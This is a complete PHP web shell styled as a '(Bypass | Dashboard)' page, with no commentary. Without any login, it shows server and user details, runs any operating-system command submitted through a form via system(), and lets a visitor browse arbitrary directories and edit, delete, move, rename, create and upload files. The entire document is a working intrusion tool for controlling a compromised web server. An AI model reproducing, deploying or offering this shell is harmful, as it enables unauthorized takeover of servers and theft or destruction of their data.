<html>
<head>
<title>
(Bypass | Dashboard)
</title>
</head>
<body>
<style type="text/css">
body{
   background-color: black;
   font-family: Courier New;
   font-size: 13px;
   color: lime;
   position:absolute;
   width:100%;
   top:0;
   left:0;
 overflow-x: hidden;
}
input
{
   resize: none;
   outline: none;
   color:black;
}
textarea
{
       display: block;
    margin-left: auto;
    margin-right: auto;
   color:#00ff00;
   background-color:#000;
   border:0px;
   font-family: Courier New;
   width: 1000px;
   height: 500px;
   resize: none;
   outline: none;

}
a:link{
   color: white;
   text-decoration: none;
}
a:visited{
   color: red;
   text-decoration: none;
}
a:hover{
   text-decoration: none;
   Color: lime;
   background-color:#5e5e5e;
}
table {
   table-layout: fixed;
   width: 100%;
   font-size: 14px;
   text-decoration: none;
   padding:0px;
   margin:0;

}
</style>
<?php 
error_reporting(0);
set_time_limit(0);
if (empty($_GET['dir'])) {
    $dir = getcwd();
} else {
    $dir = $_GET['dir'];
}
chdir($dir);
$current = $_SERVER['PHP_SELF'] . "?dir=" . $dir;
echo "Software: ".$_SERVER['SERVER_SOFTWARE']."<br>";
echo "Kernel: ".php_uname()."<br>";
echo "PHP: ".phpversion()." | User: (".get_current_user().")<br>";
echo "Server IP:<span style=color:red;> ".gethostbyname($_SERVER["HTTP_HOST"])." </span>| Your IP:<span style=color:red;>  ".$_SERVER['REMOTE_ADDR' ]."</span><br>";
echo "CWD: ".getcwd()."<br>";
echo "<pre>
</pre>";
echo "<a href = '" . $current . "&mode=system'>[ Command | </a>";
echo "<a href = '" . $current . "&mode=create'>Create File</a>";
echo "<a href = '" . $current . "&mode=upload'> | Upload File ]</a>";
echo "<pre></pre>";
$mode = $_GET['mode'];
switch ($mode) {
    case 'edit':
        $file = $_GET['file'];
        $new = $_POST['new'];
        if (empty($new)) {
            $fp = fopen($file, "r");
            $file_cont = fread($fp, filesize($file));
            $file_cont = str_replace("</textarea>", "<textarea>", $file_cont);
            echo "<form action = '" . $current . "&mode=edit&file=" . $file . "' method = 'POST'>";
            echo "File: " . $file . "<br>";
            echo "<textarea name = 'new'>" . $file_cont . "</textarea><br>";
            echo "<center><input type = 'submit' value = 'Edit'></center></form>";
        } else {
            $fp = fopen($file, "w");
            if (fwrite($fp, $new)) {
                echo $file . " Edited Successfully.<p>";
            } else {
                echo "Unable to edit " . $file . ".<p>";
            }
        }
        fclose($fp);
    break;
    case 'delete':
        $file = $_GET['file'];
        if (unlink($file)) {
            echo $file . " Deleted Successfully.<p>";
        } else {
            echo "Unable to delete " . $file . ".<p>";
        }
    break;
    case 'copy':
        $src = $_GET['src'];
        $dst = $_POST['dst'];
        if (empty($dst)) {
            echo "<form action = '" . $current . "&mode=copy&src=" . $src . "' method = 'POST'>";
            echo "Destination: <input name = 'dst'><br>";
            echo "<input type = 'submit' value = 'Copy'></form>";
        } else {
            if (copy($src, $dst)) {
                echo "Copied Successfully.<p>";
            } else {
                echo "Unable to copy " . $src . ".<p>";
            }
        }
    break;
    case 'move':
        $src = $_GET['src'];
        $dst = $_POST['dst'];
        if (empty($dst)) {
            echo "<form action = '" . $current . "&mode=move&src=" . $src . "' method = 'POST'>";
            echo "Destination: <input name = 'dst'><br>";
            echo "<input type = 'submit' value = 'Move'></form>";
        } else {
            if (rename($src, $dst)) {
                echo "Moved Successfully.<p>";
            } else {
                echo "Unable to move " . $src . ".<p>";
            }
        }
    break;
    case 'rename':
        $old = $_GET['old'];
        $new = $_POST['new'];
        if (empty($new)) {
            echo "<form action = '" . $current . "&mode=rename&old=" . $old . "' method = 'POST'>";
            echo "New name: <input name = 'new'><br>";
            echo "<input type = 'submit' value = 'Rename'></form>";
        } else {
            if (rename($old, $new)) {
                echo "Renamed Successfully.<p>";
            } else {
                echo "Unable to rename " . $old . ".<p>";
            }
        }
    break;
    case 'rmdir':
        $rm = $_GET['rm'];
        if (rmdir($rm)) {
            echo "Removed Successfully.<p>";
        } else {
            echo "Unable to remove " . $rm . ".<p>";
        }
    break;
    case 'system':
        $cmd = $_POST['cmd'];
        if (empty($cmd)) {
            echo "<form action = '" . $current . "&mode=system' method = 'POST'>";
            echo "Command: <input name = 'cmd'>";
            echo " <input type = 'submit' value = 'Run'></form><p>";
        } else {
            system($cmd);
        }
    break;
    case 'create':
        $new = $_POST['new'];
        if (empty($new)) {
            echo "<form action = '" . $current . "&mode=create' method = 'POST'>";
            echo "<tr><td>New file: <input name = 'new'></td>";
            echo "<td> <input type = 'submit' value = 'Create'></td></tr></form>
<p>";
        } else {
            if ($fp = fopen($new, "w")) {
                echo "File created successfully.<p>";
            } else {
                echo "Unable to create " . $file . ".<p>";
            }
            fclose($fp);
        }
    break;
    case 'upload':
        $temp = $_FILES['upload_file']['tmp_name'];
        $file = basename($_FILES['upload_file']['name']);
        if (empty($file)) {
            echo "<form action = '" . $current . "&mode=upload' method = 'POST' ENCTYPE='multipart/form-data'>";
            echo "Browse file: <input type = 'file' name = 'upload_file'>";
            echo "<input type = 'submit' value = 'Upload'>";
            echo "</form>
<pre>
</pre>";
        } else {
            if (move_uploaded_file($temp, $file)) {
                echo "Success<p>";
                unlink($temp);
            } else {
                echo "Unable to upload " . $file . ".<p>";
            }
        }
}
?>
<?php
clearstatcache();
echo "<pre></pre>";
echo "<table width =  90%>";
$files = scandir($dir);
foreach ($files as $file) {
    if (is_file($file)) {
        $size = round(filesize($file) / 1024, 2);
        echo "<tr><td>" . $file . "</td>";
        echo "<td>" . $size . " KB</td>";
        echo "<td>[ <a href = " . $current . "&mode=edit&file=" . $file . ">Edit</a> | <a href = " . $current . "&mode=delete&file=" . $file . ">Delete</a> | <a href = " . $current . "&mode=copy&src=" . $file . ">Copy</a> | <a href = " . $current . "&mode=move&src=" . $file . ">Move | <a href = " . $current . "&mode=rename&old=" . $file . ">Rename</a> </a> ]</td></tr>";         
    } else {
        $items = scandir($file);
        $items_num = count($items) - 2;
        echo "<tr><td>" . $file . "</td>";
        echo "<td>" . $items_num . " Items</td>";
        echo "<td><a href = " . $current . "/" . $file . ">..</a> | <a href = " . $current . "&mode=rmdir&rm=" . $file . ">Remove</a> | <a href = " . $current . "&mode=rename&old=" . $file . ">Rename</a></td></tr>";
    }
}
echo "</table>";?>
</body>
</html>